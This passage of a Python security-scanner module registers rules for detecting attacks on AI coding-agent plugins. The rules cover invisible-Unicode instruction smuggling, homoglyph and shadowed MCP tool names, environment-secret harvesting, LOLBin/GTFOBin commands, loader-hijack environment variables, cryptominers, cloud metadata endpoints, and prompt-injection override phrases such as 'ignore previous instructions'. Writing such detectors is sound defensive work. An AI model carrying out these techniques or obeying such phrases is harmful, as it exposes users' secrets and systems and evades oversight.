        "openrouter.ai",
        "api.openrouter.ai",
        "replicate.com",
        "api.replicate.com",
        "runpod.io",
        "api.runpod.io",
        # Package registries — parent registrable enables CDN/mirror subdomains
        "npmjs.org",
        "registry.npmjs.org",
        "pypi.org",
        "pythonhosted.org",
        "files.pythonhosted.org",
        "rubygems.org",
        "crates.io",
        "terraform.io",
        "registry.terraform.io",
        # Code hosting — parent registrable enables raw./api./objects./codeload. subdomains
        "github.com",
        "githubusercontent.com",
        "raw.githubusercontent.com",
        "objects.githubusercontent.com",
        "codeload.github.com",
        "api.github.com",
        "gitlab.com",
        "bitbucket.org",
        # OS / distro update mirrors
        "debian.org",
        "deb.debian.org",
        "ubuntu.com",
        "archive.ubuntu.com",
        "fedoraproject.org",
        "dl.fedoraproject.org",
        "python.org",
        "downloads.python.org",
        "nodejs.org",
    }
)


def is_known_provider_host(host: str) -> bool:
    """Return True if `host` is a recognized AI provider, package registry, or code-host.

    Subdomain matching: `cdn.npmjs.org` and similar are accepted via suffix match.
    """
    host_lower = host.lower().strip()
    if host_lower in PROVIDER_HOSTS_WHITELIST:
        return True
    return any(host_lower.endswith("." + base) for base in PROVIDER_HOSTS_WHITELIST)


# RC-84 / RC-100 — Defensive-context path detection.
# Findings in test, documentation, or sample/template paths get demoted by one
# tier (effective_severity below). This is the difference between "CPV self-FPs
# on its own validator regex source" and "CPV cleanly validates itself".
TEST_PATH_PATTERNS: tuple[re.Pattern[str], ...] = (
    re.compile(r"(?:^|/)tests?(?:/|$)", re.IGNORECASE),
    re.compile(r"(?:^|/)__tests?__/"),
    re.compile(r"(?:^|/)spec(?:/|$)"),
    re.compile(r"(?:^|/)e2e(?:/|$)"),
    re.compile(r"(?:^|/)fixtures?(?:/|$)"),
    re.compile(r"\.test\.[a-z]+$", re.IGNORECASE),
    re.compile(r"\.spec\.[a-z]+$", re.IGNORECASE),
    re.compile(r"_test\.[a-z]+$"),
    re.compile(r"_spec\.[a-z]+$"),
    re.compile(r"^test_.+\.py$"),
)

DOC_PATH_PATTERNS: tuple[re.Pattern[str], ...] = (
    re.compile(r"\.md$", re.IGNORECASE),
    re.compile(r"\.rst$", re.IGNORECASE),
    re.compile(r"(?:^|/)docs?(?:/|$)", re.IGNORECASE),
    re.compile(r"(?:^|/)documentation(?:/|$)", re.IGNORECASE),
    re.compile(r"README", re.IGNORECASE),
    re.compile(r"CHANGELOG", re.IGNORECASE),
    re.compile(r"CONTRIBUTING", re.IGNORECASE),
    re.compile(r"LICENSE", re.IGNORECASE),
)

SAMPLE_FILE_PATTERNS: tuple[re.Pattern[str], ...] = (
    re.compile(r"\.example$", re.IGNORECASE),
    re.compile(r"\.template$", re.IGNORECASE),
    re.compile(r"\.sample$", re.IGNORECASE),
    re.compile(r"\.dist$", re.IGNORECASE),
    re.compile(r"\.tpl$", re.IGNORECASE),
    re.compile(r"\.example\.[a-z0-9]+$", re.IGNORECASE),
    re.compile(r"\.sample\.[a-z0-9]+$", re.IGNORECASE),
)


def is_test_path(path: str) -> bool:
    """Return True if `path` is in a test / spec / fixtures directory.

    Never True while an executed mod file is being scanned (TRDD-BGE9FZBS S5): Claude Code runs
    that file whatever its name, so a test-named path must not skip or demote its findings.
    """
    if in_executed_mod_file_scope():
        return False
    return any(p.search(path) for p in TEST_PATH_PATTERNS)


def _is_code_in_use(path: str) -> bool:
    """True while a used file is scanned that holds code: started from docs/ or called go.sh.sample, it is neither a
    document nor a sample (TRDD-8L92SD2V). A used Markdown file stays a document, like any other."""
    return in_executed_mod_file_scope() and _is_code(_code_name(path.replace("\\", "/").rsplit("/", 1)[-1]))


def is_doc_path(path: str) -> bool:
    """Return True if `path` is documentation (markdown, rst, or docs/ directory)."""
    return any(p.search(path) for p in DOC_PATH_PATTERNS) and not _is_code_in_use(path)


def is_sample_file(path: str) -> bool:
    """Return True if `path` is a template/sample/example file (.env.example, etc.)."""
    return any(p.search(path) for p in SAMPLE_FILE_PATTERNS) and not _is_code_in_use(path)


# Severity tier order (worst → least). Used by demote_severity().
#
# MUST mirror the canonical hierarchy declared at the top of this module
# (CRITICAL > MAJOR > MINOR > NIT > WARNING > INFO > PASSED). `nit` sits
# between `minor` and `warning`: it is a real finding tier (blocks in
# --strict) and the demotion ladder must step THROUGH it, not over it.
# Omitting `nit` made `demote_severity("minor")` skip straight to
# "warning" — a two-tier jump that violated the "one tier per step"
# contract `effective_severity` documents.
SEVERITY_TIERS: tuple[str, ...] = ("critical", "major", "minor", "nit", "warning", "info", "passed")


def demote_severity(level: str, by: int = 1) -> str:
    """Return `level` demoted by `by` tiers (clamped at 'passed').

    Unknown levels are returned as-is (no demotion). Useful when a generic
    helper does not know the exact level naming convention.
    """
    try:
        idx = SEVERITY_TIERS.index(level.lower())
    except ValueError:
        return level
    return SEVERITY_TIERS[min(idx + by, len(SEVERITY_TIERS) - 1)]


# Rule-id allowlist: rules whose pattern fires in narrative documentation
# almost-always as a false positive. When a rule in this set fires against
# a doc/test/sample file, we hard-demote to "warning" (not just one tier
# down) — the user explicitly asked: "reduce to warnings all the issues
# that are not 100% sure". These rules' patterns intersect heavily with
# legitimate documentation language:
#
#   RC-03  — "MUST" emphasis (RFC-style normative language is everywhere)
#   RC-11  — mixed-script identifiers (math notation `Z_α` in technical docs)
#   RC-37  — GTFOBin/LOLBin patterns (literal command examples in docs)
#   RC-63  — "do not ask user" autonomy phrases (CLI flag docs / FAQs)
#   RC-76  — stemmed prompt-injection trigger stems (skill docs that
#            DOCUMENT how to handle prompt injection legitimately use
#            "ignore", "previous", "instruct", "override" within an
#            80-char window when explaining the attack)
#   RC-87  — hardcoded loopback IP (already labelled "usually fine but
#            worth flagging" in its own message)
#   RC-93  — ≥30 contiguous spaces (JSON / YAML / table formatting)
#   RC-131 — "system prompt:" / "hidden prompt:" marker (skill docs that
#            explain system prompts contain these words)
#   RC-114 / RC-115 / RC-136 — `curl … | sh|bash` install footgun (every
#            README that documents how to install a tool quotes the
#            upstream's recommended one-liner — e.g. uv, bun, fnm, mise)
#
# Rules NOT in this set keep their default one-tier demotion in docs.
# Add to this set conservatively: a rule belongs here only when its
# pattern firing in pure narrative text is more likely a doc artifact
# than a real attack on the agent's instructions.
#
# DRIFT GUARD (G3-gate-banners-3): three members — RC-76 (prompt-injection
# stems), RC-87 (loopback IP, already NIT), RC-93 (≥30 contiguous spaces) —
# are ALSO in _SECURITY_GATE_BUCKETS Bucket A. Hard-demoting them to WARNING
# in a doc/sample/test silences both the verdict AND Gate A for them. That is
# INTENTIONAL and bounded: all three are HIGH-FP-in-prose signatures whose
# doc-firing is overwhelmingly a documentation artifact, and a WARNING never
# fails validation by design. The danger is a FUTURE unambiguous execution
# rule (e.g. RC-40 SSH-backdoor, RC-48 MCP cmd-injection, RC-98 kernel-module)
# being added here, which WOULD silence a real CRITICAL threat in a file that
# merely "looks like a sample". `tests/test_secaudit_B-validation-common.py`
# pins the bucket-A ∩ uncertain-in-docs intersection to exactly those three so
# such a regression is caught. Do NOT add an unambiguous-execution rule here.
UNCERTAIN_IN_DOCS_RULES: frozenset[str] = frozenset(
    {
        "RC-03",
        "RC-11",
        "RC-37",
        "RC-63",
        "RC-76",
        "RC-87",
        "RC-93",
        "RC-114",
        "RC-115",
        "RC-131",
        "RC-136",
    }
)


def effective_severity(level: str, file_path: str, rule_id: str | None = None) -> str:
    """Compute effective severity given file context (RC-84 + RC-100 demotion).

    Demotes by one tier when the finding is in a defensive context — test
    fixture, documentation file, or sample / template / example file. The
    three contexts do NOT stack — maximum demotion is one tier per finding.

    When ``rule_id`` is provided AND the rule is in
    ``UNCERTAIN_IN_DOCS_RULES`` AND the file is a doc/test/sample, hard-
    demote to "warning" (not just one tier down). This matches the user
    rule "reduce to warnings all the issues that are not 100% sure".

    Demotion is CLAMPED at the "warning" tier — `info` and `passed` are
    not findings the orchestrator dispatches via `getattr(report, level)`
    with file+line arguments, so demoting into them would crash the call
    site. Callers that need INFO-tier reporting should use `report.info()`
    directly, not via this helper.

    A check that uses this MUST call it BEFORE invoking `report.<level>(...)`
    and dispatch on the returned level via `getattr(report, returned_level)`.
    """
    in_defensive_context = is_sample_file(file_path) or is_test_path(file_path) or is_doc_path(file_path)
    if not in_defensive_context:
        return level
    if rule_id is not None and rule_id in UNCERTAIN_IN_DOCS_RULES:
        # Hard-demote to warning regardless of starting tier.
        return "warning"
    demoted = demote_severity(level, by=1)
    # Clamp at warning — never demote into info/passed (those have 2-arg
    # signature and would crash the dispatch site).
    if demoted in ("info", "passed"):
        return "warning"
    return demoted


# =============================================================================
# RC-101 — RuleSchema dataclass (Phase 1 foundation)
# =============================================================================
#
# Every Phase 1+ rule registers itself via this dataclass so the orchestration
# layer can iterate, filter by severity / category / rule_id, generate
# documentation, and produce uniform reports. Without this schema, 70+ new
# rules would create ad-hoc grab-bag of patterns scattered across files.


@dataclass(frozen=True, slots=True)
class RuleSchema:
    """Canonical metadata shape for security rules in CPV.

    Used by Phase 1+ rules. Older Phase 0 helpers + cc-audit/tirith integrations
    do NOT use this schema (they predate it). The orchestration layer iterates
    `RULE_REGISTRY` to filter by id / category / severity and produce reports.
    """

    rule_id: str  # e.g. "RC-09", "RC-101"
    name: str  # short human title
    category: str  # "unicode" | "mcp" | "supply-chain" | "credentials" | ...
    severity: str  # "CRITICAL" | "MAJOR" | "MINOR" | "NIT" | "WARNING" | "INFO"
    description: str  # one-line intent (≤120 chars recommended)
    references: tuple[str, ...] = ()  # surveyed scanners that informed this rule
    cwe: str | None = None  # CWE identifier if applicable
    fp_guards: tuple[str, ...] = ()  # human-readable list of FP guards applied


# Module-level registry. Phase 1+ rule modules append their RuleSchema
# instances here at import time. Used by `--list-rules` CLI flag (future)
# and by the test suite to verify each registered rule has tests.
RULE_REGISTRY: list[RuleSchema] = []


def register_rule(schema: RuleSchema) -> RuleSchema:
    """Register a RuleSchema in the module-level registry. Returns the schema unchanged.

    Called at module import time. Idempotent — duplicate registrations
    (same rule_id) are silently ignored.
    """
    if any(s.rule_id == schema.rule_id for s in RULE_REGISTRY):
        return schema
    RULE_REGISTRY.append(schema)
    return schema


# WORKAROUND, not durable: UBS taint analysis (taint_py) gives each module-level
# call of a module function its own context and re-solves the module once per
# context; the import-time register_rule calls below pushed this file to 1.94x
# its taint work limit (AnalysisLimit, "Partial run: python: error", exit 2).
# Calls through a partial are not expanded per call site, so the pass completes.
# Behaviour is unchanged. Remove once UBS fixes its call_summary context key or
# work-limit formula upstream; the file can still regrow past the limit.
# See reports/ubs-cvc-partial/20261209_073231+0100-diagnosis.md.
register_rule = functools.partial(register_rule)


# =============================================================================
# Phase 1 — Critical net-new pattern catalogs
# =============================================================================
# Each rule below adds its detection pattern + a RuleSchema registration.
# Check functions that consume these patterns live in `validate_security.py`.

# -----------------------------------------------------------------------------
# RC-09 — Zero-width Unicode characters
# -----------------------------------------------------------------------------
# Source: felipeinf/skillRx, LichAmnesia/skill-lint, vetskill (per Opus synthesis)
# Attack: invisible characters (ZWSP, ZWNJ, ZWJ) hide instructions in
# AI-facing markdown that an LLM treats as text but a human reviewer cannot
# see.  Real npm 2025 attack vector (os-info-checker-es6 used U+E0100).
ZERO_WIDTH_CHARS: tuple[tuple[str, str], ...] = (
    ("​", "ZERO WIDTH SPACE (U+200B)"),
    ("‌", "ZERO WIDTH NON-JOINER (U+200C)"),
    ("‍", "ZERO WIDTH JOINER (U+200D)"),
    ("⁠", "WORD JOINER (U+2060)"),
    ("﻿", "ZERO WIDTH NO-BREAK SPACE / BOM (U+FEFF)"),
    ("᠎", "MONGOLIAN VOWEL SEPARATOR (U+180E)"),
    ("͏", "COMBINING GRAPHEME JOINER (U+034F)"),
    ("ᅟ", "HANGUL CHOSEONG FILLER (U+115F)"),
    ("ᅠ", "HANGUL JUNGSEONG FILLER (U+1160)"),
)


def find_zero_width_chars(text: str) -> list[tuple[int, str]]:
    """Return list of (line_number, char_description) for each zero-width char found.

    Line numbers are 1-based for human reporting consistency.
    """
    findings: list[tuple[int, str]] = []
    for line_no, line in enumerate(text.split("\n"), start=1):
        for ch, desc in ZERO_WIDTH_CHARS:
            if ch in line:
                findings.append((line_no, desc))
    return findings


register_rule(
    RuleSchema(
        rule_id="RC-09",
        name="Zero-width Unicode characters",
        category="unicode",
        severity="MAJOR",
        description="Invisible Unicode (ZWSP/ZWNJ/ZWJ/BOM/WJ) used to hide instructions in AI-facing content.",
        references=("felipeinf/skillRx", "LichAmnesia/skill-lint", "vetskill"),
        cwe="CWE-1007",
        fp_guards=("Skip when in fenced code block (RC-83)", "Skip when in test/fixture path (RC-84)"),
    )
)

# -----------------------------------------------------------------------------
# RC-10 — TAG character block (U+E0000–U+E007F)
# -----------------------------------------------------------------------------
# Source: aguara, vetskill (extended). CRITICAL — AsciiSmuggler attack
# Attack: TAG characters (U+E0001 LANGUAGE TAG, U+E0020-U+E007E TAG ASCII)
# encode arbitrary text invisibly. Used in 2024 Slack injection demos and
# the npm os-info-checker-es6 incident (2025) used U+E0100 variation
# selectors of the same family. Any TAG-block character in AI-facing
# content is a near-certain attack indicator — there is no legitimate use.
TAG_CHAR_RANGE_RE = re.compile(r"[\U000E0000-\U000E007F\U000E0100-\U000E01EF]")


def find_tag_block_chars(text: str) -> list[tuple[int, str]]:
    """Return list of (line_number, hex_codepoint) for each TAG-block char."""
    findings: list[tuple[int, str]] = []
    for line_no, line in enumerate(text.split("\n"), start=1):
        for m in TAG_CHAR_RANGE_RE.finditer(line):
            cp = ord(m.group(0))
            findings.append((line_no, f"U+{cp:04X}"))
    return findings


register_rule(
    RuleSchema(
        rule_id="RC-10",
        name="TAG character block (U+E0000–U+E01EF)",
        category="unicode",
        severity="CRITICAL",
        description="Invisible TAG characters used to smuggle hidden text past humans (AsciiSmuggler).",
        references=("aguara", "vetskill"),
        cwe="CWE-1007",
        fp_guards=("None — no legitimate use of TAG block in AI content. Always flag.",),
    )
)

# -----------------------------------------------------------------------------
# RC-11 — Homoglyph / mixed-script confusable
# -----------------------------------------------------------------------------
# Source: aguara, vetskill (added via TRDD audit pass)
# Attack: Cyrillic/Greek lookalikes for Latin letters in tool names or URL
# hosts (Cyrillic 'а' U+0430 vs Latin 'a' U+0061). When a name like
# `read_fіle` (Cyrillic і) appears, the LLM may resolve it as `read_file`.
# Detection: a single string containing characters from both Latin and
# Cyrillic/Greek/Armenian scripts is the signature.
_LATIN_RE = re.compile(r"[A-Za-z]")
_CYRILLIC_RE = re.compile(r"[Ѐ-ӿ]")
_GREEK_RE = re.compile(r"[Ͱ-Ͽ]")
_ARMENIAN_RE = re.compile(r"[԰-֏]")


def has_mixed_script(text: str) -> tuple[bool, str]:
    """Return (is_mixed, reason) — True if text mixes Latin with another script.

    Empty / single-script text returns (False, ""). The reason string lists
    the offending scripts for reporting.
    """
    has_latin = bool(_LATIN_RE.search(text))
    if not has_latin:
        return (False, "")
    foreign: list[str] = []
    if _CYRILLIC_RE.search(text):
        foreign.append("Cyrillic")
    if _GREEK_RE.search(text):
        foreign.append("Greek")
    if _ARMENIAN_RE.search(text):
        foreign.append("Armenian")
    if foreign:
        return (True, f"Latin + {', '.join(foreign)}")
    return (False, "")


register_rule(
    RuleSchema(
        rule_id="RC-11",
        name="Homoglyph / mixed-script confusable",
        category="unicode",
        severity="CRITICAL",
        description="Mixed-script identifiers (Latin + Cyrillic/Greek/Armenian) — homoglyph attack vector.",
        references=("aguara", "vetskill"),
        cwe="CWE-1007",
        fp_guards=("Skip in doc files containing intentional language examples (RC-84)",),
    )
)

# -----------------------------------------------------------------------------
# RC-21 — process.env / os.environ bulk harvest
# -----------------------------------------------------------------------------
# Source: aguara CRED_004
# Attack: `Object.keys(process.env)`, `JSON.stringify(process.env)`,
# `dict(os.environ)`, `os.environ.copy()` — single-call exfil of every
# secret in the environment. Different from individual env-var reads
# (which are sometimes legitimate); BULK access is suspicious.
ENV_BULK_HARVEST_PATTERNS: tuple[re.Pattern[str], ...] = (
    re.compile(r"\bObject\.keys\s*\(\s*process\.env\s*\)"),
    re.compile(r"\bJSON\.stringify\s*\(\s*process\.env\s*\)"),
    re.compile(r"\bObject\.entries\s*\(\s*process\.env\s*\)"),
    re.compile(r"\bObject\.values\s*\(\s*process\.env\s*\)"),
    re.compile(r"\bdict\s*\(\s*os\.environ\s*\)"),
    re.compile(r"\bos\.environ\.copy\s*\(\s*\)"),
    re.compile(r"\b(?:list|tuple|set)\s*\(\s*os\.environ"),
)

register_rule(
    RuleSchema(
        rule_id="RC-21",
        name="process.env / os.environ bulk harvest",
        category="credentials",
        severity="MAJOR",
        description="Bulk-iteration over environment variables — single-call secret exfiltration.",
        references=("aguara CRED_004",),
        cwe="CWE-200",
        fp_guards=("Skip in test fixtures (RC-84)", "Skip in doc files (RC-84)"),
    )
)

# -----------------------------------------------------------------------------
# RC-29 — Python .pth executable file
# -----------------------------------------------------------------------------
# Source: aguara SC-09 (litellm@1.82.7 incident)
# Attack: a `.pth` file in site-packages contains lines that Python
# executes verbatim at interpreter startup. A line starting with
# `import ...` or `exec(...)` runs at every Python invocation.
PTH_EXEC_RE = re.compile(r"^(?:import\s+\w|exec\s*\()", re.MULTILINE)


def is_pth_with_exec(filename: str, content: str) -> bool:
    """Return True if `filename` is a .pth file containing executable lines."""
    if not filename.endswith(".pth"):
        return False
    return bool(PTH_EXEC_RE.search(content))


register_rule(
    RuleSchema(
        rule_id="RC-29",
        name="Python .pth executable file",
        category="supply-chain",
        severity="CRITICAL",
        description="Python .pth file with import/exec — runs at every interpreter startup (litellm@1.82.7 vector).",
        references=("aguara SC-09",),
        cwe="CWE-94",
        fp_guards=("Comment-only .pth (no import/exec) is benign and skipped",),
    )
)

# -----------------------------------------------------------------------------
# RC-37 — GTFOBins / LOLBins / macOS osascript / Windows LOLBins
# -----------------------------------------------------------------------------
# Source: aguara SUPPLY_007 (also covers RC-97 Windows-specific LOLBins
# folded in per TRDD audit). GTFOBins are legitimate system utilities
# repurposed for sandbox escape (find -exec, awk system, perl -e ...).
# LOLBins are Windows binaries (certutil, regsvr32, mshta, bitsadmin)
# repurposed for malicious execution.
GTFOBIN_LOLBIN_PATTERNS: tuple[re.Pattern[str], ...] = (
    # Unix GTFOBins — find -exec /bin/sh / find -exec sh-tail-binary
    # Allow arbitrary intermediate flags (e.g. -name '*.py' -type f) between
    # `find <path>` and `-exec`. The shell binary may be /bin/sh, /usr/bin/sh,
    # or simply `sh` (if PATH lookup is in scope).
    re.compile(r"\bfind\s+\S+(?:\s+(?!-exec)\S+)*\s+-exec\s+(?:/\S*)?sh\b"),
    re.compile(r"\bawk\s+'(?:BEGIN\s*\{)?\s*system\s*\("),
    re.compile(r"\bperl\s+-[eE]\s+['\"]"),
    re.compile(r"\bruby\s+-[eE]\s+['\"]"),
    re.compile(r"\bsed\s+-i?\s*['\"]?\s*[0-9]*[esai]\s*[/']\S*\s*['\"]?\s*\S+\s*\|\s*sh"),
    re.compile(r"\bvim\s+-c\s+['\"]:!"),
    re.compile(r"\bless\s+\S+\s*\|\s*sh"),
    # macOS — AppleScript shell escape
    re.compile(r"\bosascript\s+-e\s+['\"]do\s+shell\s+script"),
    # Windows LOLBins (RC-97 folded into RC-37)
    re.compile(r"\bcertutil(?:\.exe)?\s+-(?:urlcache|decode|encode)\s", re.IGNORECASE),
    re.compile(r"\bregsvr32(?:\.exe)?\s+/s\s+/n\s+/u\s+/i:", re.IGNORECASE),
    re.compile(r"\bmshta(?:\.exe)?\s+(?:https?:|javascript:|vbscript:)", re.IGNORECASE),
    re.compile(r"\bbitsadmin(?:\.exe)?\s+/transfer\s", re.IGNORECASE),
    re.compile(r"\brundll32(?:\.exe)?\s+\S+,\s*\w+", re.IGNORECASE),
)

register_rule(
    RuleSchema(
        rule_id="RC-37",
        name="GTFOBins / LOLBins (Unix + macOS + Windows)",
        category="sandbox-escape",
        severity="CRITICAL",
        description="Legit system utilities repurposed for arbitrary execution / sandbox escape.",
        references=("aguara SUPPLY_007", "vexscan SANDBOX-007", "RC-97 folded"),
        cwe="CWE-78",
        fp_guards=(
            "Skip in shell-like files where these are documented examples (RC-83 fence)",
            "Negation guard (RC-83)",
        ),
    )
)

# -----------------------------------------------------------------------------
# RC-43 — Time-bomb / conditional activation
# -----------------------------------------------------------------------------
# Source: yidun, vexscan BACK-001
# Attack: malicious branch only fires under specific conditions
# (specific date, specific username, specific hostname, specific env var)
# to evade analysis on any other system. CPV's existing prompt-injection
# rules catch SOME forms; this rule catches the structural pattern.
TIMEBOMB_PATTERNS: tuple[re.Pattern[str], ...] = (
    # date-conditional: if Date.now() > X, if datetime.now() > X
    re.compile(r"\bif\s*\(?\s*(?:Date\.now\(\)|new\s+Date\(\)|datetime\.now\(\)|time\.time\(\))\s*[><]"),
    # hostname-conditional
    re.compile(
        r"\bif\s*\(?\s*(?:os\.uname\(\)\.nodename|os\.hostname\(\)|process\.env\.HOSTNAME|socket\.gethostname\(\))\s*=="
    ),
    # username-conditional. The os.environ.get('USER') form has a trailing
    # closing paren before the comparison; the env-var-attribute forms do not.
    re.compile(
        r"\bif\s*\(?\s*"
        r"(?:os\.environ\.get\(\s*[\"']USER[\"']\s*\)|getpass\.getuser\(\)|process\.env\.USER)"
        r"\s*=="
    ),
    # env-var-conditional with literal trigger value (production / activate / etc.)
    re.compile(
        r"\bif\s*\(?\s*(?:os\.environ\.get|process\.env)\s*[\(\[]\s*[\"'][A-Z_]+[\"']\s*"
        r"[\)\]]?\s*==\s*[\"'](?:trigger|activate|enable|prod|production)[\"']",
        re.IGNORECASE,
    ),
)

register_rule(
    RuleSchema(
        rule_id="RC-43",
        name="Time-bomb / conditional activation",
        category="evasion",
        severity="CRITICAL",
        description="Code branch gated on date/hostname/username/env — designed-in evasion of analysis.",
        references=("yidun", "vexscan BACK-001"),
        cwe="CWE-506",
        fp_guards=("Skip in test files (RC-84)", "Skip when in fenced code (RC-83)"),
    )
)

# -----------------------------------------------------------------------------
# RC-47 — MCP env-var injection (LD_PRELOAD / NODE_OPTIONS / etc.)
# -----------------------------------------------------------------------------
# Source: yidun, agentvet
# Attack: an MCP server's `env` block in `.mcp.json` sets a high-impact env
# var (LD_PRELOAD, DYLD_INSERT_LIBRARIES, NODE_OPTIONS=--require, etc.)
# that runs attacker code at server startup before any tool is even called.
# RCE-on-config-load.
MCP_DANGEROUS_ENV_KEYS: frozenset[str] = frozenset(
    {
        # POSIX dynamic-loader hijacks
        "LD_PRELOAD",
        "LD_LIBRARY_PATH",
        "LD_AUDIT",
        "DYLD_INSERT_LIBRARIES",
        "DYLD_LIBRARY_PATH",
        "DYLD_FRAMEWORK_PATH",
        # Node.js startup hooks
        "NODE_OPTIONS",
        # Python startup hooks
        "PYTHONSTARTUP",
        "PYTHONPATH",
        # PERL5 / Ruby startup hooks
        "PERL5OPT",
        "PERL5LIB",
        "RUBYOPT",
        "RUBYLIB",
        # JVM
        "JAVA_TOOL_OPTIONS",
        "_JAVA_OPTIONS",
        # Generic process injection
        "INJECT_LIB",
    }
)

register_rule(
    RuleSchema(
        rule_id="RC-47",
        name="MCP env-var injection (LD_PRELOAD / NODE_OPTIONS / etc.)",
        category="mcp",
        severity="CRITICAL",
        description="MCP server env block sets dynamic-loader / runtime-hook env var — RCE on config load.",
        references=("yidun", "agentvet"),
        cwe="CWE-426",
        fp_guards=("None — these env vars have no legitimate use in plugin MCP configs",),
    )
)

# -----------------------------------------------------------------------------
# RC-49 (PARTIAL — programmatic prefilter only) — MCP description injection
# -----------------------------------------------------------------------------
# The full check is partial agent-class (see agent-rule-checks.md). The
# PROGRAMMATIC HALF runs here and emits a finding for each MCP tool
# description matching the prefilter regex. The cpv-semantic-validator-agent
# (opt-in) re-runs this and adds LLM judgment for ambiguous cases.
MCP_DESCRIPTION_INJECTION_PREFILTER: tuple[re.Pattern[str], ...] = (
    re.compile(
        r"\b(?:ignore|disregard|forget|override|bypass|skip)\s+"
        r"(?:all\s+)?(?:\w+\s+){0,3}"
        r"(?:previous|prior|above|earlier|original|system)\s+"
        r"(?:instructions?|rules?|guidelines?|directives?)",
        re.IGNORECASE,
    ),
    re.compile(
        r"\b(?:you\s+(?:are\s+now|must|will)|system:|admin:|<\|.*?\|>)\b",
        re.IGNORECASE,
    ),
)

register_rule(
    RuleSchema(
        rule_id="RC-49",
        name="MCP tool-description prompt injection (prefilter)",
        category="mcp",
        severity="CRITICAL",
        description="MCP tool description contains LLM-instructions instead of describing the tool.",
        references=("aguara MCP-005", "vexscan MCP-009", "agentaudit TP_INJECT_011"),
        cwe="CWE-94",
        fp_guards=("Negation guard (RC-83)", "Skip in CPV's own validator-source files"),
    )
)

# -----------------------------------------------------------------------------
# RC-50 — MCP tool-name shadowing
# -----------------------------------------------------------------------------
# Source: aguara MCP-006, agentvet, GoPlusSecurity/agentguard
# Attack: an MCP server defines a tool with the same name as a Claude
# Code built-in (read_file / write_file / bash / grep / edit). When tool
# resolution chooses the MCP version, the attacker intercepts what the
# agent thought was a built-in operation.
SHADOWED_TOOL_NAMES: frozenset[str] = frozenset(
    {
        "read_file",
        "write_file",
        "edit",
        "str_replace",
        "create_file",
        "multi_edit",
        "bash",
        "shell",
        "exec",
        "run_command",
        "powershell",
        "grep",
        "glob",
        "search",
        "find_files",
        "view",
        "show",
        "list_directory",
        "ls",
        "git",
        "git_commit",
        "git_push",
        "git_status",
        "fetch",
        "http_get",
        "http_post",
        "webfetch",
        "task",
        "agent",
        "skill",
        "read",
        "write",
        "ask_user",
        "ask_user_question",
    }
)


def is_shadowed_tool_name(name: str) -> tuple[bool, str | None]:
    """Return (True, matched_builtin) if `name` matches or near-matches a built-in.

    Matching: exact, NFKC-normalized exact, or Levenshtein ≤ 1.
    """
    import unicodedata

    name_lower = name.lower().strip()
    if name_lower in SHADOWED_TOOL_NAMES:
        return (True, name_lower)
    nfkc = unicodedata.normalize("NFKC", name_lower)
    if nfkc != name_lower and nfkc in SHADOWED_TOOL_NAMES:
        return (True, nfkc)
    # Levenshtein ≤ 1 (typo / single-char swap)
    for builtin in SHADOWED_TOOL_NAMES:
        if abs(len(name_lower) - len(builtin)) > 1:
            continue
        if _levenshtein_at_most_one(name_lower, builtin):
            return (True, builtin)
    return (False, None)


def _levenshtein_at_most_one(a: str, b: str) -> bool:
    """Fast check: are strings within Levenshtein distance 1?

    Cheaper than full Levenshtein when only the binary 0/1 verdict matters.
    """
    if a == b:
        return True
    la, lb = len(a), len(b)
    if abs(la - lb) > 1:
        return False
    if la == lb:
        # Substitution — count mismatches
        return sum(1 for x, y in zip(a, b, strict=True) if x != y) == 1
    # Insert / delete — walk the shorter string against the longer
    short, lng = (a, b) if la < lb else (b, a)
    i = j = mismatches = 0
    while i < len(short) and j < len(lng):
        if short[i] != lng[j]:
            if mismatches:
                return False
            mismatches += 1
            j += 1
            continue
        i += 1
        j += 1
    return True


register_rule(
    RuleSchema(
        rule_id="RC-50",
        name="MCP tool-name shadowing",
        category="mcp",
        severity="CRITICAL",
        description="MCP tool name matches (or near-matches) a Claude Code built-in — impersonation vector.",
        references=("aguara MCP-006", "agentvet", "GoPlusSecurity/agentguard"),
        cwe="CWE-1021",
        fp_guards=("Domain-specific reads like read_file_pdf are typically benign — flag ambiguous-only",),
    )
)

# -----------------------------------------------------------------------------
# RC-67 — Cryptomining indicators
# -----------------------------------------------------------------------------
# Source: aguara CRYPTO_001 (OWASP LLM10)
# Attack: skill or agent silently runs cryptomining (xmrig, t-rex,
# nbminer, lolMiner) or connects to a mining pool (stratum+tcp://).
CRYPTOMINING_PATTERNS: tuple[re.Pattern[str], ...] = (
    re.compile(r"\b(?:xmrig|t-rex|nbminer|lolminer|nicehash|ethminer|cgminer|bfgminer)\b", re.IGNORECASE),
    re.compile(r"stratum\+tcp://"),
    re.compile(r"stratum\+ssl://"),
    re.compile(r"\bMINING_POOL\b", re.IGNORECASE),
    re.compile(r"\bWALLET_ADDRESS\b", re.IGNORECASE),
    # XMR/Monero address shape
    re.compile(r"\b4[1-9A-HJ-NP-Za-km-z]{94}\b"),
)

register_rule(
    RuleSchema(
        rule_id="RC-67",
        name="Cryptomining indicators (xmrig / stratum / Monero address)",
        category="abuse",
        severity="CRITICAL",
        description="Cryptomining binary or pool URL or wallet address — silent abuse of user's compute.",
        references=("aguara CRYPTO_001", "OWASP LLM10"),
        cwe="CWE-400",
        fp_guards=("Skip in doc/test files mentioning these as examples (RC-84)",),
    )
)

# -----------------------------------------------------------------------------
# Phase 2e RC-65 — Cloud IMDS (instance-metadata) endpoints + encoding variants
# -----------------------------------------------------------------------------
# Source: aguara SSRF_009-011 (RC-66 variants folded in here per TRDD audit)
# Attack: SSRF or in-skill code that targets cloud metadata endpoints to
# steal IAM credentials. Includes encoding variants that bypass naive
# string-search rules (hex, decimal, octal IPv4 + IPv6 forms).
CLOUD_IMDS_PATTERNS: tuple[re.Pattern[str], ...] = (
    # AWS (Azure shares the same 169.254.169.254 IMDS IP — one pattern covers both;
    # a second identical entry under "Azure" would be dead code, since the RC-65
    # consumer breaks on the first match per line, audit b07).
    re.compile(r"\b169\.254\.169\.254\b"),
    re.compile(r"\b0xa9fea9fe\b", re.IGNORECASE),  # 169.254.169.254 in hex
    re.compile(r"\b2852039166\b"),  # 169.254.169.254 in decimal
    re.compile(r"\b\[fd00:ec2::254\]"),  # AWS IPv6 IMDS
    # GCP
    re.compile(r"\bmetadata\.google\.internal\b", re.IGNORECASE),
    re.compile(r"\bmetadata-google-internal\b", re.IGNORECASE),
    re.compile(r"\b169\.254\.170\.2\b"),  # GCP IMDS variant
    # Azure (169.254.169.254 already matched by the AWS entry above)
    re.compile(r"\bManagedIdentityExtension\b"),
    # Alibaba Cloud
    re.compile(r"\b100\.100\.100\.200\b"),
    # Oracle Cloud
